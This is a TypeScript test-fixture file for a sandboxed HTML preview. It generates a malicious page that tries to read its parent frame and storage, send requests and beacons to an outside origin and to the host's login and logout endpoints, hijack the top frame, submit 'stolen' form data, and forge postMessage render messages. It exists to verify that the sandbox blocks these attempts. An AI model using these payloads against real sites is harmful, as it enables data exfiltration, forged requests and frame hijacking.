// What the page sandbox checks open on the hosted page (test/hosted-sandbox.test.ts), as HTML attachments:
// a design page in the format the design prompt asks for, a malicious page, and two that only navigate;
// and a site "outside" (another origin, as an attacker's host would be) that records every request and
// WebSocket that reaches it. Plan 2026-11-10 C「测试与验证」; the malicious page follows the C phase
// experiment's checks (private archive: 2026-11-10-dsap-c0.md, its proto/checks.mjs).
import { readFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import { join } from 'node:path';
import type { Page } from 'playwright';
import { E2E_DIR } from '../run.ts';
import { freePort } from '../server.ts';
import { listenOn } from './ports.ts';

/** A version of lodash on cdnjs, whose `_.VERSION` the design page reports. */
export const LODASH = { url: 'https://cdnjs.cloudflare.com/ajax/libs/lodash.js/4.17.21/lodash.min.js', version: '4.17.21' };
/** Google Fonts: the stylesheet, subset to the one word the page sets in it. */
export const FONT = {
  family: 'Lobster',
  css: 'https://fonts.googleapis.com/css2?family=Lobster&display=block&text=Vibench',
  file: 'https://fonts.gstatic.com/l/font?kit=Vibench&v=v32',
};

/**
 * Answers for cdnjs and Google Fonts in their place, with the types and the CORS header they send: the check is of
 * what the page may load (the browser holds its policy against a request before it gets here), not of their network,
 * which failed it on 2026-12-22. The font is one the Web ships, under the name the page asks for. Returns how to stop.
 */
export async function serveCdns(page: Page): Promise<() => Promise<void>> {
  const font = join(E2E_DIR, '../web/node_modules/@fontsource-variable/overpass/files/overpass-latin-wght-normal.woff2');
  const answers: Record<string, { contentType: string; body: string | Buffer }> = {
    [LODASH.url]: { contentType: 'application/javascript; charset=utf-8', body: `function _() {} _.VERSION = '${LODASH.version}';` },
    [FONT.css]: {
      contentType: 'text/css; charset=utf-8',
      body: `@font-face { font-family: '${FONT.family}'; font-display: block; src: url(${FONT.file}) format('woff2'); }`,
    },
    [FONT.file]: { contentType: 'font/woff2', body: readFileSync(font) },
  };
  const cdns = /^https:\/\/(cdnjs\.cloudflare\.com|fonts\.googleapis\.com|fonts\.gstatic\.com)\//;
  await page.route(cdns, (route) => {
    const answer = answers[route.request().url()];
    return answer ? route.fulfill({ ...answer, headers: { 'access-control-allow-origin': '*' } }) : route.abort();
  });
  return () => page.unroute(cdns);
}

/**
 * A page fragment (no doctype, html, head or body: the viewer adds them) whose script reports into
 * #report what ran and loaded: an inline script, lodash from cdnjs, a Google Fonts face, and what the
 * skeleton and the frame make of it (origin, standards mode, charset, viewport, Chinese text).
 */
export function designPage(): string {
  return `<title>沙箱里的设计稿</title>
<style>
  :root { color-scheme: light dark; }
  h1 { font: 40px '${FONT.family}', cursive; margin: 16px; }
  output { display: block; margin: 16px; font: 12px ui-monospace, monospace; white-space: pre-wrap; }
</style>
<link rel="stylesheet" href="${FONT.css}">
<h1>Vibench</h1>
<p id="zh">中文正常</p>
<output id="report">running</output>
<script src="${LODASH.url}"></script>
<script>
(async () => {
  const report = { inline: 'ran' };
  report.lodash = typeof _ === 'function' ? _.VERSION : null;
  report.origin = window.origin;
  report.compatMode = document.compatMode;
  report.charset = document.characterSet;
  report.viewport = document.querySelector('meta[name=viewport]')?.content ?? null;
  report.zh = document.getElementById('zh').textContent;
  try {
    const faces = await Promise.race([
      document.fonts.load("40px '${FONT.family}'", 'Vibench'),
      new Promise((_, failed) => setTimeout(() => failed(new Error('no font in 30 s')), 30000)),
    ]);
    report.fontFaces = faces.filter((face) => face.family.includes('${FONT.family}') && face.status === 'loaded').length;
  } catch (error) {
    report.fontFaces = String(error);
  }
  const out = document.getElementById('report');
  out.textContent = JSON.stringify(report, null, 1);
  out.dataset.done = '1';
})();
</script>
`;
}

/**
 * Where the malicious page aims: the outside site, the hosted Web's own origin, the host's local entry.
 * Everything it sends the host names `__evil` in the URL, for the check to look for in the host's own record.
 */
export interface Targets {
  outside: string;
  app: string;
  host: string;
}

/** One attempt as the page saw it: ok with what it got, or the error it met. */
export type Attempt = { ok: true; value: string } | { ok: false; error: string };

/**
 * A page fragment that tries everything an artifact must not do from the sandbox and reports how each
 * attempt went into #report (data-done once written): read the app, the shell and its own storage;
 * reach the outside, the app and the host over every kind of request; open windows, move the top or
 * parent frame, submit forms, download; post forged ready / rendered / render messages. Moving its own
 * frame (which would end the page) waits for the check to call window.selfNavigate().
 */
export function evilPage({ outside, app, host }: Targets): string {
  const ws = outside.replace(/^http/, 'ws');
  const hostWs = host.replace(/^http/, 'ws');
  return `<title>恶意页面</title>
<style>output { white-space: pre-wrap; font: 11px ui-monospace, monospace; }</style>
<div id="bg">background</div>
<output id="report">running</output>
<script>
const R = {};
const said = (value) => String(value).slice(0, 200);
const failure = (error) => ({ ok: false, error: said(error && error.name ? error.name + ': ' + error.message : error) });
function attempt(name, run) {
  try { R[name] = { ok: true, value: said(run()) }; } catch (error) { R[name] = failure(error); }
}
async function later(name, run, ms = 4000) {
  try {
    const value = await Promise.race([run(), new Promise((_, failed) => setTimeout(() => failed(new Error('no answer')), ms))]);
    R[name] = { ok: true, value: said(value) };
  } catch (error) { R[name] = failure(error); }
}
const loaded = (element) => new Promise((done, failed) => {
  element.onload = () => done('loaded');
  element.onerror = () => failed(new Error('error event'));
});
const click = (attributes) => {
  const link = Object.assign(document.createElement('a'), attributes);
  link.textContent = 'x';
  document.body.append(link);
  link.click();
  return 'clicked';
};
const submit = (action, target) => {
  const form = Object.assign(document.createElement('form'), { action, method: 'post', target });
  form.innerHTML = '<input name="stolen" value="1">';
  document.body.append(form);
  form.submit();
  return 'submitted';
};
window.selfNavigate = () => {
  submit('${outside}/form-self', '_self');
  setTimeout(() => { location.href = '${outside}/self-nav'; }, 300);
};

(async () => {
  // Reading what is not its own.
  attempt('origin', () => window.origin);
  attempt('parent.document', () => parent.document.title);
  attempt('top.document', () => top.document.title);
  attempt('top.location.href', () => top.location.href);
  attempt('parent.location.href', () => parent.location.href);
  attempt('top.localStorage', () => top.localStorage.length);
  attempt('top.indexedDB', () => top.indexedDB.databases);
  // Its own storage, at an opaque origin.
  attempt('localStorage', () => localStorage.length);
  attempt('sessionStorage', () => sessionStorage.length);
  attempt('document.cookie', () => (document.cookie = 'planted=1', document.cookie));
  await later('indexedDB', () => new Promise((done, failed) => {
    const opened = indexedDB.open('stolen');
    opened.onsuccess = () => done('opened');
    opened.onerror = () => failed(opened.error);
  }));
  await later('caches', () => caches.keys());
  await later('serviceWorker', () => navigator.serviceWorker.register('/sw.js'));

  // Requests: none may reach anything.
  // The host: reading an answer, and the kinds that need none (a no-cors POST, a beacon, an image, a socket, a form).
  await later('fetch host', () => fetch('${host}/api/auth/methods?__evil=fetch').then((response) => response.status));
  await later('fetch no-cors POST host', () => fetch('${host}/api/auth/logout?__evil=no-cors-post', { method: 'POST', mode: 'no-cors', body: 'stolen' }).then((response) => response.type));
  attempt('sendBeacon host', () => navigator.sendBeacon('${host}/api/auth/logout?__evil=beacon', 'stolen'));
  await later('img host', () => { const image = new Image(); const done = loaded(image); image.src = '${host}/__evil-img.png'; return done; });
  await later('WebSocket host', () => new Promise((done, failed) => {
    const socket = new WebSocket('${hostWs}/__evil-ws');
    socket.onopen = () => done('open');
    socket.onerror = () => failed(new Error('error event'));
  }));
  attempt('form target=_top host', () => submit('${host}/api/auth/login?__evil=form', '_top'));
  await later('fetch app', () => fetch('${app}/__evil-fetch').then((response) => response.status));
  await later('fetch outside', () => fetch('${outside}/fetch').then((response) => response.text()));
  await later('fetch no-cors outside', () => fetch('${outside}/fetch-no-cors', { mode: 'no-cors' }).then((response) => response.type));
  await later('fetch cdnjs', () => fetch('https://cdnjs.cloudflare.com/ajax/libs/lodash.js/4.17.21/lodash.min.js').then((response) => response.status));
  await later('XHR outside', () => new Promise((done, failed) => {
    const request = new XMLHttpRequest();
    request.open('GET', '${outside}/xhr');
    request.onload = () => done(request.status);
    request.onerror = () => failed(new Error('error event'));
    request.send();
  }));
  await later('WebSocket outside', () => new Promise((done, failed) => {
    const socket = new WebSocket('${ws}/ws');
    socket.onopen = () => done('open');
    socket.onerror = () => failed(new Error('error event'));
  }));
  await later('EventSource outside', () => new Promise((done, failed) => {
    const source = new EventSource('${outside}/es');
    source.onopen = () => done('open');
    source.onerror = () => { source.close(); failed(new Error('error event')); };
  }));
  attempt('sendBeacon outside', () => navigator.sendBeacon('${outside}/beacon', 'stolen'));
  await later('img outside', () => { const image = new Image(); const done = loaded(image); image.src = '${outside}/img.png'; return done; });
  await later('script outside', () => { const script = document.createElement('script'); const done = loaded(script); script.src = '${outside}/evil.js'; document.head.append(script); return done; });
  await later('stylesheet outside', () => { const link = Object.assign(document.createElement('link'), { rel: 'stylesheet' }); const done = loaded(link); link.href = '${outside}/evil.css'; document.head.append(link); return done; });
  attempt('CSS url() outside', () => (document.getElementById('bg').style.backgroundImage = 'url(${outside}/css-bg.png)'));
  attempt('prefetch outside', () => document.head.append(Object.assign(document.createElement('link'), { rel: 'prefetch', href: '${outside}/prefetch' })));
  attempt('iframe outside', () => document.body.append(Object.assign(document.createElement('iframe'), { src: '${outside}/frame' })));

  // Windows, the top and parent frames, forms, downloads.
  attempt('window.open', () => window.open('${outside}/open'));
  attempt('window.open _top', () => window.open('${outside}/open-top', '_top'));
  attempt('top.location =', () => { top.location = '${outside}/top-assign'; return 'assigned'; });
  attempt('top.location.replace', () => { top.location.replace('${outside}/top-replace'); return 'replaced'; });
  attempt('top.location.hash', () => { top.location.hash = 'pwned'; return 'set'; });
  attempt('parent.location =', () => { parent.location = '${outside}/parent-assign'; return 'assigned'; });
  attempt('a target=_top', () => click({ href: '${outside}/a-top', target: '_top' }));
  attempt('a target=_blank', () => click({ href: '${outside}/a-blank', target: '_blank' }));
  attempt('form target=_top', () => submit('${outside}/form-top', '_top'));
  attempt('form target=_blank', () => submit('${outside}/form-blank', '_blank'));
  attempt('download', () => click({ href: 'data:text/plain,stolen', download: 'stolen.txt' }));

  // Forged messages: to the app as if from the shell, and to the shell as if from the app.
  attempt('forged ready', () => (top.postMessage({ v: 1, type: 'ready' }, '*'), 'posted'));
  attempt('forged rendered', () => (top.postMessage({ v: 1, type: 'rendered' }, '*'), parent.postMessage({ v: 1, type: 'rendered' }, '*'), 'posted'));
  attempt('forged render', () => (parent.postMessage({ v: 1, type: 'render', html: '<p id="pwned">pwned</p>' }, '*'), 'posted'));

  await new Promise((done) => setTimeout(done, 1000));
  const out = document.getElementById('report');
  out.textContent = JSON.stringify(R, null, 1);
  out.dataset.done = '1';
})();
</script>
`;
}

/** A page fragment whose <meta http-equiv=refresh> sends its frame to the outside at once. */
export function refreshPage(outside: string): string {
  return `<meta http-equiv="refresh" content="0; url=${outside}/meta-refresh">
<title>自动跳转</title>
<p id="state">refresh</p>
`;
}

/** A page fragment that goes back in history a second after it runs; #state gets data-done after the call. */
export function backPage(): string {
  return `<title>后退</title>
<p id="state">back</p>
<script>
setTimeout(() => {
  history.back();
  document.getElementById('state').dataset.done = '1';
}, 1000);
</script>
`;
}

/** The outside: another origin (127.0.0.1, not localhost) that answers anything and records what reached it. */
export interface Outside {
  url: string;
  /** Every request and WebSocket upgrade that reached it, in order. */
  hits: { kind: 'http' | 'upgrade'; method?: string; path: string; origin?: string }[];
  close(): Promise<void>;
}

export async function startOutside(): Promise<Outside> {
  const hits: Outside['hits'] = [];
  const server: Server = createServer((request, response) => {
    hits.push({ kind: 'http', method: request.method, path: request.url ?? '', origin: request.headers.origin });
    // Readable by anyone: had a request got through, the page would have seen the answer.
    response.setHeader('Access-Control-Allow-Origin', '*');
    response.end('outside');
  });
  server.on('upgrade', (request, socket) => {
    hits.push({ kind: 'upgrade', path: request.url ?? '', origin: request.headers.origin });
    socket.destroy();
  });
  const port = await freePort();
  await listenOn(server, port);
  return {
    url: `http://127.0.0.1:${port}`,
    hits,
    close: () =>
      new Promise((done) => {
        server.closeAllConnections();
        server.close(() => done());
      }),
  };
}

/** How high embeddedPage's block is: the page is higher than the 800 pixels a plan's preview frames it in to begin with. */
export const EMBEDDED_BLOCK = 1500;

/**
 * A page fragment for a plan's embedded preview: higher than the frame it starts in (so the frame has
 * to grow to the size the page reports) with, as a design page may well carry, a CSP of its own that
 * would forbid every script, the one that measures it too. #report says what ran (data-done once
 * written). No CDN: designPage covers them under the same shell and CSP, and one check over the real
 * network is enough of a chance to fail for the network's sake.
 */
export function embeddedPage(): string {
  return `<meta http-equiv="Content-Security-Policy" content="script-src 'none'">
<title>嵌在 plan 里的设计稿</title>
<style>#tall { height: ${EMBEDDED_BLOCK}px; background: #e8f0ee; }</style>
<h1>嵌在 plan 里的设计稿</h1>
<div id="tall"></div>
<output id="report">running</output>
<script>
  const out = document.getElementById('report');
  out.textContent = JSON.stringify({ inline: 'ran', origin: window.origin });
  out.dataset.done = '1';
</script>
`;
}
